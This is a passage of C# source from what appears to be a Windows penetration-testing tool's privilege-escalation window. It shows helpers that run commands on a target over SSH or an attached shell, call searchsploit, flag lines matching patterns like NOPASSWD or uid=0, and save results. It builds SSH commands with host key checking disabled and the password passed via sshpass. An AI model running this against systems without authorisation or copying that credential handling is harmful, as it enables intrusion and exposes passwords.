                var tcs    = new TaskCompletionSource();
                var ct     = _cts?.Token ?? CancellationToken.None;

                var prevTap = MainWindow.Instance.ShellOutputTap;
                MainWindow.Instance.ShellOutputTap = line =>
                {
                    prevTap?.Invoke(line);
                    if (line.Contains(marker))
                        tcs.TrySetResult();
                    else
                        sb.AppendLine(line);
                    if (ct.IsCancellationRequested)
                        tcs.TrySetResult();
                };

                MainWindow.Instance.SendToActiveShell($"{cmd}; echo '{marker}'");

                await Task.WhenAny(tcs.Task, Task.Delay(8_000));
                MainWindow.Instance.ShellOutputTap = prevTap;

                return sb.ToString();
            }
            else
            {
                return await App.Wsl.RunAsync(BuildSshCmd(cmd));
            }
        }

        // Runs cmd locally in WSL (searchsploit etc.)
        private async Task RunLocally(string cmd)
        {
            AppendOut($"[LOCAL] {cmd}\n");
            await App.Tools.RunAsync(cmd, AppendLine, _cts!.Token);
        }

        private string BuildSshCmd(string cmd)
        {
            var escaped = cmd.Replace("'", "'\\''");
            var ssh = $"ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10 -p {SshPort} {SshUser}@{SshHost} '{escaped}' 2>&1";
            if (!string.IsNullOrEmpty(SshPass))
            {
                var passEscaped = SshPass.Replace("'", "'\\''");
                return $"sshpass -p '{passEscaped}' {ssh}";
            }
            return ssh;
        }

        private bool ValidateSsh()
        {
            if (!HasSsh)
            {
                AppendOut("[!] Introduce el host SSH del target primero.\n");
                SetStatus("Falta host SSH");
                return false;
            }
            return true;
        }

        // ── UI helpers ────────────────────────────────────────────────
        private void Start(string msg)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            TxtOutput.Text = "";
            SetStatus(msg);
            AppendOut($"[*] {msg}\n");
        }

        private void Done()
        {
            SetStatus("Done");
            AppendOut("\n[+] Completado.");
        }

        private void AppendSection(string title)
        {
            var line = new string('═', 50);
            TxtOutput.Text += $"\n{line}\n  {title}\n{line}\n";
            TxtOutput.ScrollToEnd();
        }

        private void SetStatus(string s) => TxtStatus.Text = s;

        private void AppendLine(string l)
        {
            Dispatcher.BeginInvoke(() =>
            {
                if (Regex.IsMatch(l, @"VULNERABLE|CVE-|exploit|password|NOPASSWD|root|uid=0", RegexOptions.IgnoreCase))
                    _findings++;
                TxtOutput.Text += l + "\n";
                TxtOutput.ScrollToEnd();
            });
        }

        private void AppendOut(string l) { TxtOutput.Text += l; TxtOutput.ScrollToEnd(); }

        private void BtnStop_Click(object sender, RoutedEventArgs e) { _cts?.Cancel(); SetStatus("Cancelado"); }
        private void BtnClear_Click(object sender, RoutedEventArgs e) { TxtOutput.Text = ""; _findings = 0; TxtFindings.Text = ""; SetStatus("Ready"); }

        private void BtnSave_Click(object sender, RoutedEventArgs e)
        {
            var dlg = new Microsoft.Win32.SaveFileDialog
            {
                Filter = "Text files (*.txt)|*.txt",
                FileName = $"privesc_{App.Config.Target}_{DateTime.Now:yyyyMMdd_HHmm}.txt"
            };
            if (dlg.ShowDialog() == true) File.WriteAllText(dlg.FileName, TxtOutput.Text);
        }
    }

    internal static class PrivEscExtensions
    {
        public static string IfEmpty2(this string s, string fallback) =>
            string.IsNullOrWhiteSpace(s) ? fallback : s;
    }
}
